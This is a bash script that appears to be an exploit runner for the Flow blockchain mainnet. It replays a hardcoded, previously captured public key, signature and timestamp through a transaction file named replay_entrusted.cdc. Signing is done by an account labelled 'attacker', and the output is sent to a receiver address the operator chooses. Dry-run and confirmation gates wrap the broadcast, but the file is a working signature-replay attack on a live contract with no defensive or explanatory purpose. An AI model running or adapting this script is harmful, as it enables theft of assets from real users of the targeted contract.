#!/usr/bin/env bash
set -euo pipefail
# Guarded Flow Cadence runner for EX-102.
# Default: --dry-run preflight (read-only script execution; no signing/broadcast).
# Broadcast only with --broadcast AND CONFIRM_BROADCAST=YES + FLOW_ADDRESS/FLOW_PRIVATE_KEY/FLOW_RECEIVER.
# Keys are read from env and written only to a 0600 temporary flow.json removed on exit; never printed.
HERE="$(cd "$(dirname "$0")" && pwd)"
FLOW_CLI="${FLOW_CLI:-flow}"
MODE="${1:---dry-run}"
AGENCY_ADDR="${AGENCY_ADDR:-0xe06b3e160d04ca42}"
ENTRUSTED_ADDR="${ENTRUSTED_ADDR:-0xb863a5c15d583baa}"
PLATFORM="${PLATFORM:-Fixes}"
PLATFORM_ID="${PLATFORM_ID:-72b3407c-9bef-4246-84d6-876bcf3062fc}"
PUBKEY="${PUBKEY:-9e6be5797eb35875b15f5020afe722bfad0ba55e2bea42bfddc9abbeeeeeccc92ef1a2bc0d4ad5e5c6e7ef0f71d9a9d3533a95b178d8d19c2c0588f827fd83d5}"
SIG="${SIG:-0b2b5a2d977c55a1d66e7e63f18da66f53d631b86429ce97279c3c40f141094751cd08fa5f598884ea07209be256519618c0d0501805826beef137e1c0c7a435}"
TIMESTAMP="${TIMESTAMP:-1723462999885}"

usage() {
  cat <<EOF
Usage: $0 [--dry-run|--broadcast|--build]
Default --dry-run: read-only Flow CLI preflight script (no key, no broadcast).
--broadcast: requires CONFIRM_BROADCAST=YES, FLOW_ADDRESS, FLOW_PRIVATE_KEY, FLOW_RECEIVER;
             derives temporary flow.json (mode 0600, deleted on exit) and sends tx/replay_entrusted.cdc.
--build: requires FLOW_ADDRESS, FLOW_PRIVATE_KEY; builds unsigned transaction only (no broadcast).
Env names only: FLOW_CLI, FLOW_ADDRESS, FLOW_PRIVATE_KEY, FLOW_RECEIVER, CONFIRM_BROADCAST.
EOF
}

preflight() {
  echo "== read-only preflight via $FLOW_CLI =="
  "$FLOW_CLI" scripts execute "$HERE/scripts/preflight.cdc" \
    --config-path "$HERE/flow.json" --network mainnet --output json
  echo "== preflight complete (no signing, no broadcast) =="
}

case "$MODE" in
  -h|--help) usage; exit 0 ;;
  --dry-run|dry-run|preflight)
    preflight
    exit 0 ;;
  --broadcast|build)
    if [[ "$MODE" == "--broadcast" && "${CONFIRM_BROADCAST:-}" != "YES" ]]; then
      echo "ABORT: --broadcast requires CONFIRM_BROADCAST=YES" >&2; exit 7
    fi
    if [[ -z "${FLOW_ADDRESS:-}" || -z "${FLOW_PRIVATE_KEY:-}" ]]; then
      echo "ABORT: FLOW_ADDRESS and FLOW_PRIVATE_KEY env vars required" >&2; exit 5
    fi
    if [[ "$MODE" == "--broadcast" && -z "${FLOW_RECEIVER:-}" ]]; then
      echo "ABORT: FLOW_RECEIVER env var required for broadcast" >&2; exit 5
    fi
    preflight
    TMPDIR_SAFE="$(mktemp -d)"
    chmod 700 "$TMPDIR_SAFE"
    cleanup() { rm -rf "$TMPDIR_SAFE"; }
    trap cleanup EXIT INT TERM
    PKFILE="$TMPDIR_SAFE/attacker.pkey"
    umask 077
    printf '%s\n' "$FLOW_PRIVATE_KEY" > "$PKFILE"
    ADDR_CLEAN="${FLOW_ADDRESS#0x}"
    cat > "$TMPDIR_SAFE/flow.json" <<JSON
{
  "networks": { "mainnet": "access.mainnet.nodes.onflow.org:9000" },
  "accounts": {
    "attacker": {
      "address": "$ADDR_CLEAN",
      "key": { "type": "file", "location": "attacker.pkey" }
    }
  },
  "contracts": {}
}
JSON
    chmod 600 "$TMPDIR_SAFE/flow.json"
    if [[ "$MODE" == "build" ]]; then
      echo "== building unsigned transaction (no broadcast) =="
      "$FLOW_CLI" transactions build "$HERE/tx/replay_entrusted.cdc" \
        "$AGENCY_ADDR" "$PLATFORM" "$PLATFORM_ID" "$PUBKEY" "$SIG" "$TIMESTAMP" "$FLOW_RECEIVER" \
        --proposer attacker --payer attacker --authorizer attacker \
        --config-path "$TMPDIR_SAFE/flow.json" --network mainnet --output json
      exit 0
    fi
    echo "== BROADCASTING replay transaction via Flow access node =="
    "$FLOW_CLI" transactions send "$HERE/tx/replay_entrusted.cdc" \
      "$AGENCY_ADDR" "$PLATFORM" "$PLATFORM_ID" "$PUBKEY" "$SIG" "$TIMESTAMP" "$FLOW_RECEIVER" \
      --signer attacker --proposer attacker --payer attacker --authorizer attacker \
      --config-path "$TMPDIR_SAFE/flow.json" --network mainnet --compute-limit 9999 -y
    ;;
  *) usage; exit 2 ;;
esac
